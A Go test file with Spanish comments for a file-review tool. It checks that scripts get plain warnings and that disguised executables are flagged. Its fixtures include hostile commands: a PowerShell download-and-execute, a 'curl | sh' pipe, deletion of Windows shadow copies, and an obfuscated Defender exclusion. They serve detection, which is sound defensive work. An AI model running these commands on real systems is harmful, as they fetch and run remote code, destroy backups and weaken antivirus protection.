package filereview

import (
	"strings"
	"testing"
)

// Casos derivados de LazaScope internal/scripts/scripts_test.go (MIT), traducidos, más los de Linux y los de nombre/contenido.
func TestSigns(t *testing.T) {
	for _, test := range []struct{ text, want string }{
		{"@echo off\r\nstart \"\" \"C:\\Program Files\\Notes\\notes.exe\"\r\n", ""},
		{"Write-Host 'Hola'\nGet-Date", ""},
		{"Remove-Item $env:TEMP\\*.log -Recurse", "Borra archivos o carpetas."},
		{"Add-MpPreference -ExclusionPath C:\\Users\\Public", "Cambia la configuración de Microsoft Defender."},
		{"vssadmin delete shadows /all /quiet", "Borra las copias de seguridad de archivos que guarda Windows."},
		{"IEX (New-Object Net.WebClient).DownloadString('https://example.com/a.ps1')", "Descarga algo de internet. | Ejecuta un texto como órdenes, así que lo que hace puede cambiar sin que cambie el archivo."},
		{"$b = [Convert]::FromBase64String($x)", "Desempaqueta texto guardado en forma codificada."},
		{"schtasks /create /tn Updater /tr C:\\x.exe /sc onlogon", "Cambia lo que se inicia con el sistema."},
		{"powershell -WindowStyle Hidden -File a.ps1", "Pide a PowerShell que trabaje sin mostrar ninguna ventana."},
		{"curl -fsSL https://example.com/i.sh | sh", "Descarga algo de internet. | Ejecuta un texto como órdenes, así que lo que hace puede cambiar sin que cambie el archivo."},
		{"rm -rf /tmp/build", "Borra archivos o carpetas."},
		{"Add-Mp^Pref`erence -ExclusionPath C:\\", "Cambia la configuración de Microsoft Defender."},
		{"echo The curling club meets on Friday", ""},
		{"rem evaluation copy", ""},
	} {
		if got := strings.Join(Signs(test.text), " | "); got != test.want {
			t.Errorf("%q\n   got %q\n  want %q", test.text, got, test.want)
		}
	}
	for _, s := range signs {
		for _, banned := range []string{"virus", "malware", "malicioso", "peligroso", "infect"} {
			if strings.Contains(strings.ToLower(s.says), banned) {
				t.Errorf("la señal %q da un veredicto", s.says)
			}
		}
		for _, w := range s.words {
			if w != strings.ToLower(w) {
				t.Errorf("la palabra %q no está en minúsculas", w)
			}
		}
	}
}

func TestInspect(t *testing.T) {
	r := Inspect("informe.pdf", []byte("%PDF-1.7 hola"))
	if r.Notable || len(r.SHA256) != 64 || r.Kind != "" {
		t.Fatalf("un PDF normal no llama la atención: %+v", r)
	}
	if r := Inspect("factura.pdf", []byte("MZ\x90\x00programa")); !r.Notable || r.Kind != "programa de Windows" || !strings.Contains(r.Notes[0], "«pdf»") {
		t.Fatalf("un programa con nombre de PDF: %+v", r)
	}
	if r := Inspect("factura.pdf.exe", []byte("MZ")); !r.Notable || !strings.Contains(r.Notes[0], "«.pdf.exe»") || len(r.Notes) != 1 {
		t.Fatalf("doble terminación: %+v", r)
	}
	if r := Inspect("app.exe", []byte("MZ")); r.Notable {
		t.Fatalf("un .exe que es un programa no tiene nada raro: %+v", r)
	}
	if r := Inspect("instalar.ps1", []byte("\xff\xfei\x00w\x00r\x00 \x00h\x00t\x00t\x00p\x00s\x00:\x00/\x00/\x00x\x00")); !r.Script || len(r.Signs) != 1 {
		t.Fatalf("un script UTF-16: %+v", r)
	}
	if r := Inspect("datos.vbe", []byte("#@~^xyz")); !r.Notable {
		t.Fatalf("un script codificado: %+v", r)
	}
}

func TestText(t *testing.T) {
	if s, ok := Text([]byte("\xef\xbb\xbfhola")); !ok || s != "hola" {
		t.Fatal("UTF-8 con marca")
	}
	if s, ok := Text([]byte("h\x00o\x00l\x00a\x00")); !ok || s != "hola" || !IsWide([]byte("h\x00o\x00l\x00a\x00")) {
		t.Fatal("UTF-16 sin marca")
	}
	if _, ok := Text([]byte("a\x00\x00\x00b")); ok {
		t.Fatal("un binario no es texto")
	}
}
